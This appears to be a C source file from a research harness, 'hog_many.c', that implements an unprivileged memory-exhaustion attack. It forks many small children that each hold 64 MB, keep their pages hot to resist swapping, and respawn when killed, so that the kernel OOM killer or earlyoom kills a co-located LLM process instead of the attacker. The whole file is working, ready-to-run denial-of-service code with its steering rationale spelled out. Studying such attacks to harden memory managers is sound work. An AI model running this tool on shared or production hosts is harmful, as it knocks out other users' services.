/* =============================================================================
 * attacker/hog_many.c  (Refs #14)
 *
 * Unprivileged "many small processes" memory hog -- the DIMVA pattern. No root,
 * no capabilities. Runs as the `attacker` user in user.slice.
 *
 * A small parent forks many children. Each child allocates and touches a modest
 * amount (default 64 MB, --child-mb) and then holds it. Children are spawned one
 * every --spawn-ms up to --children N, or forever with --until-killed.
 *
 * Why many small children (the steering trick): the kernel OOM killer and
 * earlyoom both kill the single process with the *highest* oom_score. If the
 * attacker's memory is split across many children that are each smaller than
 * the LLM's resident set AT THE MOMENT OF THE OOM, then no individual attacker
 * process is the fattest target -- so the one kill the score-based managers make
 * can land on the big victim (the LLM) instead of on the attacker. A single
 * giant hog, by contrast, usually just gets itself killed. Reclaim shrinks an
 * mmap'd LLM to roughly 115-240 MB resident under this attack (its live oom_score
 * in results/control/steer_sweep.csv), so 64 MB children stay below it, while
 * 256 MB+ children do not and get killed instead (results/control/integrity-checks.md).
 *
 * --respawn replaces killed children so the aggregate pressure is sustained even
 * as the manager picks children off. --progress-file gets the total MiB believed
 * live across all children, every ~0.5 s, for the harness.
 *
 * Children do NOT alter their own oom_score_adj (unprivileged; can't lower it).
 * The comm of the parent and every child is "hog_many" (the exe name).
 * ===========================================================================*/
#define _DEFAULT_SOURCE
#include <errno.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define MIB (1024UL * 1024UL)
#define PAGE 4096UL
#define MAX_CHILDREN 65536

static volatile sig_atomic_t stop_flag = 0;
static pid_t children[MAX_CHILDREN];
static int n_children = 0;

static const char *progress_path = NULL;
static char progress_tmp[4096];

static double now_mono(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static void on_term(int sig) { (void)sig; stop_flag = 1; }

static void write_progress(size_t total_mib) {
    if (!progress_path) return;
    FILE *f = fopen(progress_tmp, "w");
    if (!f) return;
    fprintf(f, "%zu\n", total_mib);
    fclose(f);
    rename(progress_tmp, progress_path);
}

/* Child body: allocate child_mb (1 MiB at a time, touching every page), then
 * keep the pages hot until SIGTERM (parent cleanup) or SIGKILL (OOM). Never
 * returns on its own. */
static void child_run(long child_mb) {
    size_t held = 0;
    unsigned char **blocks = (unsigned char **)malloc((size_t)child_mb * sizeof(*blocks));
    if (!blocks) _exit(1);
    for (long i = 0; i < child_mb; i++) {
        unsigned char *p = (unsigned char *)malloc(MIB);
        if (!p) break;
        for (size_t off = 0; off < MIB; off += PAGE)
            p[off] = 1;
        blocks[held++] = p;
    }
    for (;;) {
        for (size_t j = 0; j < held; j++)
            for (size_t off = 0; off < MIB; off += PAGE)
                blocks[j][off] ^= 1;  /* touch EVERY page so none swaps out (swap=on) */
        usleep(250 * 1000);
    }
}

static pid_t spawn_child(long child_mb) {
    pid_t pid = fork();
    if (pid == 0) {
        /* Reset the terminate handler so the parent can kill children cleanly. */
        signal(SIGTERM, SIG_DFL);
        signal(SIGINT, SIG_DFL);
        child_run(child_mb);
        _exit(0);
    }
    return pid;  /* >0 in parent, -1 on failure */
}

/* Reap any exited children. Returns how many were reaped (i.e. died, whether
 * OOM-killed or otherwise), and compacts the live-children array. */
static int reap_children(void) {
    int reaped = 0, status;
    pid_t pid;
    while ((pid = waitpid(-1, &status, WNOHANG)) > 0) {
        for (int i = 0; i < n_children; i++) {
            if (children[i] == pid) {
                children[i] = children[--n_children];
                reaped++;
                break;
            }
        }
    }
    return reaped;
}

static void kill_all_children(void) {
    for (int i = 0; i < n_children; i++)
        kill(children[i], SIGKILL);
    while (waitpid(-1, NULL, 0) > 0) { /* reap all */ }
    n_children = 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
        "Usage: %s [--child-mb N] [--spawn-ms MS] [--children N | --until-killed]\n"
        "          [--respawn] [--progress-file PATH]\n\n"
        "  --child-mb N       MiB each child allocates and touches (default 64)\n"
        "  --spawn-ms MS      delay between spawns (default 200)\n"
        "  --children N       spawn up to N children, then hold (default 64)\n"
        "  --until-killed     keep spawning children forever\n"
        "  --respawn          replace children that die (sustains pressure)\n"
        "  --progress-file P  write total MiB live across children to P every ~0.5s\n",
        argv0);
}

int main(int argc, char **argv) {
    long child_mb = 64;
    long spawn_ms = 200;
    long max_children = 64;
    int until_killed = 0;
    int respawn = 0;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--child-mb") == 0 && i + 1 < argc) {
            child_mb = strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--spawn-ms") == 0 && i + 1 < argc) {
            spawn_ms = strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--children") == 0 && i + 1 < argc) {
            max_children = strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--until-killed") == 0) {
            until_killed = 1;
        } else if (strcmp(argv[i], "--respawn") == 0) {
            respawn = 1;
        } else if (strcmp(argv[i], "--progress-file") == 0 && i + 1 < argc) {
            progress_path = argv[++i];
        } else if (strcmp(argv[i], "-h") == 0 || strcmp(argv[i], "--help") == 0) {
            usage(argv[0]);
            return 0;
        } else {
            fprintf(stderr, "hog_many: unknown/incomplete option: %s\n", argv[i]);
            usage(argv[0]);
            return 2;
        }
    }
    if (child_mb <= 0) { fprintf(stderr, "hog_many: --child-mb must be > 0\n"); return 2; }
    if (progress_path)
        snprintf(progress_tmp, sizeof(progress_tmp), "%s.tmp", progress_path);

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_term;
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGINT, &sa, NULL);

    long total_spawned = 0;
    double last_spawn = 0.0, last_progress = 0.0;

    while (!stop_flag) {
        int reaped = reap_children();
        if (reaped && respawn)
            total_spawned -= reaped;  /* allow the freed slots to be refilled */

        double t = now_mono();
        int want_more = until_killed || total_spawned < max_children;
        if (want_more && n_children < MAX_CHILDREN &&
            (t - last_spawn) * 1000.0 >= (double)spawn_ms) {
            pid_t pid = spawn_child(child_mb);
            if (pid > 0) {
                children[n_children++] = pid;
                total_spawned++;
                last_spawn = t;
            } else {
                /* fork refused (RLIMIT_NPROC / memory). Hold what we have. */
                last_spawn = t;
            }
        }

        if (t - last_progress >= 0.5) {
            write_progress((size_t)n_children * (size_t)child_mb);
            last_progress = t;
        }
        usleep(50 * 1000);
    }

    kill_all_children();
    write_progress(0);
    return 0;
}
